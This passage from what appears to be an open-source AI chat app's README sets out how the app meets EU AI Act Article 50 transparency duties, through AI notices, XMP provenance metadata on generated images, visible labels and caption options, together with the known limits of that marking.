therefore falls outside the deployer definition; running one in any professional capacity does not.

| | Provider duties | Deployer duties |
|---|---|---|
| **50(1)** | Design the system so users are told they are dealing with an AI | — |
| **50(2)** | Mark synthetic output machine-readably | — |
| **50(3)** | — | Tell people exposed to emotion recognition or biometric categorisation |
| **50(4)** | — | Disclose deepfakes, and AI text published on matters of public interest |

The practical consequence: **the provider duties are the ones the code can actually discharge**, and
Queriocity does so unconditionally — you cannot turn the AI notice or the metadata marking off. The
deployer duties are judgement calls about *how a particular output is used*, which no program can
make. The app can only supply the means: the on-screen badge and the optional caption bar exist so a
deployer has something to disclose *with*.

If you deploy this professionally, that judgement is yours. Queriocity cannot tell whether a given
image is a deepfake under Art 3(60) — whether it resembles a real person, place or event closely
enough to pass as authentic — so leave the image caption setting on unless you are making that call
yourself, output by output.

### What the app does

| Obligation | How it is met |
|---|---|
| **50(1)** — tell users they are dealing with an AI | Notice on the sign-in and registration pages, and a standing line under the chat input for sessions restored from a cookie or the PWA |
| **50(2)** — mark generated output machine-readably | Every generated PNG carries an XMP packet with IPTC `DigitalSourceType: trainedAlgorithmicMedia` in an `iTXt` chunk; downloaded SVGs get the same in a `<metadata>` element; exported chats carry provenance front-matter |
| **50(3)** — emotion recognition, biometric categorisation | Not applicable — Queriocity does neither |
| **50(4)** — visible disclosure of deepfakes | An "AI-generated" badge next to every generated image, plus an optional caption composited into downloads (Settings → Image labelling, on by default) and a disclosure footer on printed chats |
| **50(5)** — clear, at the first interaction | The sign-in notice precedes any use |

Marking is applied in `src/shared/ai-provenance.ts`, shared by the server (which marks images as it
writes them) and the client (which re-applies it after a download redraw, since a canvas re-encode
discards every chunk it does not understand). The XMP packet records three things:

```xml
<photoshop:DigitalSourceType>…/digitalsourcetype/trainedAlgorithmicMedia</photoshop:DigitalSourceType>
<xmp:CreatorTool>Queriocity 0.18.0 (model: stable-diffusion-xl-base-1.0)</xmp:CreatorTool>
<q:GenerativeModel>stable-diffusion-xl-base-1.0</q:GenerativeModel>
```

`DigitalSourceType` is the standard IPTC field and the one that matters for Article 50.
`CreatorTool` is free text, so the model is named there too — many readers show only that field.
`q:GenerativeModel` is a Queriocity namespace: there is no agreed XMP property for the generating
model yet, and `CreatorTool` means the *software*, so a separate machine-readable field avoids
overloading it.

**The model is only recorded if `IMAGE_MODEL` is set.** It is optional — without it the diffusion
server picks its own default, which the app has no way of learning — so both mentions are omitted
rather than guessed at, and `CreatorTool` reads as a bare `Queriocity 0.18.0`. Set it if you want
the model in your image metadata, even when you only serve one model. Note also that it records what
was *requested*: a server that aliases or ignores the name will not be reflected.

### The generation prompt in image metadata

Most diffusion servers write the prompt they were given into a `parameters` text chunk in the PNG.
Queriocity does not add this and does not remove it — it is genuinely useful for reproducing or
tweaking a generation later, and these are your own images on your own server.

It does mean the prompt travels with any image you share, so **the two ways of saving an image
differ deliberately**:

| How the image is saved | Caption bar | `parameters` prompt chunk | Provenance metadata |
|---|---|---|---|
| Right-click → *Save image as* | no | **kept** | yes |
| **Download PNG** link | per setting | **stripped** | yes |

The download link always redraws the image through a canvas, whether or not it is captioning, and
the browser's encoder discards every chunk it does not recognise. That makes the link a single
predictable "sanitised copy" action — the caption setting changes only whether the file is labelled,
never what else is in it. Right-click remains the way to get the file exactly as the server stored
it, prompt included.

Queriocity re-applies its own provenance marking after the redraw, which is why the last column holds
in both rows. It carries the *original* chunk across rather than building a new one, so the model
name survives — the browser has no way of knowing which model produced the image.

### Known limits

- **Text marking is weak.** No interoperable machine-readable marking exists for plain text, and
  Queriocity does not control the model, so it cannot apply anything at generation time. Exports get
  front-matter and printed copies get a footer; that is the extent of what is feasible. Article
  50(2) qualifies the duty by what is "technically feasible" and by the state of the art.
- **Metadata does not survive everything.** Most social platforms re-encode uploads and drop the
  chunk. That is what the optional burned-in caption is for.
- **No C2PA.** Signed [Content Credentials](https://c2pa.org/) would be the rigorous answer, but they
  need a signing certificate and a trusted issuer — self-signed manifests verify as untrusted. This
  is the natural upgrade path if the project ever needs it.
- **Text-to-speech is out of scope.** It uses the browser's own `speechSynthesis` voice, not a model
  Queriocity provides, and produces no file.
- **The caption only covers the download link.** Saving an image straight out of the browser skips
  it, and a screenshot defeats it entirely. The machine-readable marking — the part that is actually
  a provider duty — is present on every path regardless.

None of the above is legal advice.

---

## License

MIT — see [LICENSE.md](LICENSE.md)
